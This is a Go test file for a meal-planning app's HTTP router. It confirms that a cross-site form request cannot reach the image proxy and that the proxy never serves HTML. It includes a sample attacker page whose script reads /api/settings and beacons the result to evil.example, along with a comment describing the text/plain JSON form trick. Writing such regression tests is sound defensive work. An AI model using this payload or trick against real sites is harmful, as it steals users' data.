package http_test

import (
	"bytes"
	"encoding/json"
	"image"
	"image/png"
	"io"
	"log/slog"
	"net"
	nethttp "net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/jaltszeimer/plantry/backend/internal/adapters/httpfetch"
	transport "github.com/jaltszeimer/plantry/backend/internal/transport/http"
	"github.com/jaltszeimer/plantry/backend/internal/transport/http/handlers"
)

const attackerPage = `<html><script>fetch("/api/settings").then(r=>r.text()).then(t=>navigator.sendBeacon("https://evil.example/",t))</script></html>`

// upstream serves body as contentType and counts its hits. Its URL uses a
// public-looking name; proxyRouter dials every name on 127.0.0.1.
func upstream(t *testing.T, contentType string, body []byte) (string, *atomic.Int32) {
	t.Helper()
	var hits atomic.Int32
	srv := httptest.NewServer(nethttp.HandlerFunc(func(w nethttp.ResponseWriter, _ *nethttp.Request) {
		hits.Add(1)
		w.Header().Set("Content-Type", contentType)
		_, _ = w.Write(body)
	}))
	t.Cleanup(srv.Close)
	u, err := url.Parse(srv.URL)
	require.NoError(t, err)
	return "http://attacker.test:" + u.Port() + "/p", &hits
}

func proxyRouter(logs *bytes.Buffer) nethttp.Handler {
	dialLoopback := func(string) ([]net.IP, error) { return []net.IP{net.ParseIP("127.0.0.1")}, nil }
	public := func(string) ([]net.IP, error) { return []net.IP{net.ParseIP("93.184.216.34")}, nil }
	return transport.NewRouter(slog.New(slog.NewJSONHandler(logs, nil)), nil, transport.Handlers{
		ImageProxy: handlers.NewImageProxyHandler(httpfetch.GuardedClient(dialLoopback, true), public),
	})
}

func post(h nethttp.Handler, path, body string, headers map[string]string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(nethttp.MethodPost, path, strings.NewReader(body))
	req.Host = "plantry.lan:8080"
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

// The reviewed exploit: a page on another site auto-submits a text/plain
// form whose body is valid JSON, and the proxy used to answer with the
// attacker's HTML on Plantry's origin. Now the request never reaches the
// handler, and the upstream is never fetched.
func TestRouter_CrossSiteFormToImageProxyIsRefused(t *testing.T) {
	target, hits := upstream(t, "text/html", []byte(attackerPage))
	// <input name='{"url":"<target>","a":"' value='"}'> with enctype=text/plain
	formBody := `{"url":"` + target + `","a":"="}`

	cases := map[string]struct {
		headers map[string]string
		status  int
		key     string
	}{
		"modern browser": {map[string]string{
			"Content-Type": "text/plain", "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate", "Origin": "https://evil.example",
		}, nethttp.StatusForbidden, "error.request.cross_site"},
		"browser without Sec-Fetch-Site": {map[string]string{
			"Content-Type": "text/plain", "Origin": "https://evil.example",
		}, nethttp.StatusForbidden, "error.request.cross_site"},
		"text/plain without any origin header": {map[string]string{
			"Content-Type": "text/plain",
		}, nethttp.StatusUnsupportedMediaType, "error.request.content_type"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			var logs bytes.Buffer
			rec := post(proxyRouter(&logs), "/api/image/fetch-url", formBody, tc.headers)

			assert.Equal(t, tc.status, rec.Code)
			assert.NotContains(t, rec.Header().Get("Content-Type"), "text/html")
			assert.NotContains(t, rec.Body.String(), "<script>")
			var body map[string]any
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &body))
			assert.Equal(t, tc.key, body["message_key"])
			assert.Zero(t, hits.Load(), "upstream was fetched")
			assert.Contains(t, logs.String(), `"request_id"`)
		})
	}
}

// The app's own request (same origin, JSON) still cannot turn the proxy into
// an HTML relay: a page is refused as not an image.
func TestRouter_ImageProxyNeverRelaysHTML(t *testing.T) {
	target, hits := upstream(t, "text/html", []byte(attackerPage))
	var logs bytes.Buffer
	rec := post(proxyRouter(&logs), "/api/image/fetch-url", `{"url":"`+target+`"}`, map[string]string{
		"Content-Type": "application/json", "Sec-Fetch-Site": "same-origin", "Origin": "http://plantry.lan:8080",
	})
	assert.Equal(t, nethttp.StatusBadRequest, rec.Code)
	assert.Equal(t, "application/json", rec.Header().Get("Content-Type"))
	assert.Contains(t, rec.Body.String(), "error.image.not_image")
	assert.EqualValues(t, 1, hits.Load())
}

// The image field's request works end to end through the middleware.
func TestRouter_ImageProxySameOriginImage(t *testing.T) {
	var buf bytes.Buffer
	require.NoError(t, png.Encode(&buf, image.NewRGBA(image.Rect(0, 0, 3, 3))))
	target, _ := upstream(t, "image/png", buf.Bytes())

	var logs bytes.Buffer
	rec := post(proxyRouter(&logs), "/api/image/fetch-url", `{"url":"`+target+`"}`, map[string]string{
		"Content-Type": "application/json", "Sec-Fetch-Site": "same-origin", "Origin": "http://localhost:5173",
	})
	require.Equal(t, nethttp.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, "image/png", rec.Header().Get("Content-Type"))
	assert.Equal(t, "sandbox", rec.Header().Get("Content-Security-Policy"))
	_, err := png.Decode(io.NopCloser(rec.Body))
	assert.NoError(t, err)
}

// The guards cover every /api route, not just the proxy, and leave the
// upload's multipart body and body-less posts alone.
func TestRouter_GuardsCoverTheWholeAPI(t *testing.T) {
	var logs bytes.Buffer
	h := proxyRouter(&logs)

	rec := post(h, "/api/setup/complete", "", map[string]string{"Sec-Fetch-Site": "cross-site"})
	assert.Equal(t, nethttp.StatusForbidden, rec.Code)

	rec = post(h, "/api/plan/generate", `{}`, map[string]string{"Content-Type": "text/plain"})
	assert.Equal(t, nethttp.StatusUnsupportedMediaType, rec.Code)

	rec = post(h, "/api/foods/7/image", "--b--\r\n", map[string]string{"Content-Type": "multipart/form-data; boundary=b", "Sec-Fetch-Site": "same-origin"})
	assert.NotEqual(t, nethttp.StatusUnsupportedMediaType, rec.Code)
	assert.NotEqual(t, nethttp.StatusForbidden, rec.Code)

	rec = post(h, "/api/foods/7/image", `{}`, map[string]string{"Content-Type": "application/json"})
	assert.Equal(t, nethttp.StatusUnsupportedMediaType, rec.Code)

	rec = post(h, "/api/setup/complete", "", map[string]string{"Sec-Fetch-Site": "same-origin"})
	assert.NotEqual(t, nethttp.StatusUnsupportedMediaType, rec.Code)
	assert.NotEqual(t, nethttp.StatusForbidden, rec.Code)
}

func TestRouter_TrustedOriginsReachTheGuard(t *testing.T) {
	body := `{"url":"http://x.test/a.png"}`
	hdr := map[string]string{"Origin": "https://plantry.example.com", "Content-Type": "application/json"}
	build := func(trusted []string) nethttp.Handler {
		return transport.NewRouter(slog.New(slog.NewJSONHandler(io.Discard, nil)), nil, transport.Handlers{
			ImageProxy:     handlers.NewImageProxyHandler(httpfetch.GuardedClient(nil, false), nil),
			TrustedOrigins: trusted,
		})
	}
	assert.Equal(t, nethttp.StatusForbidden, post(build(nil), "/api/image/fetch-url", body, hdr).Code)
	assert.NotEqual(t, nethttp.StatusForbidden, post(build([]string{"https://plantry.example.com"}), "/api/image/fetch-url", body, hdr).Code)
	other := map[string]string{"Origin": "https://evil.example", "Content-Type": "application/json"}
	assert.Equal(t, nethttp.StatusForbidden, post(build([]string{"https://plantry.example.com"}), "/api/image/fetch-url", body, other).Code)
}
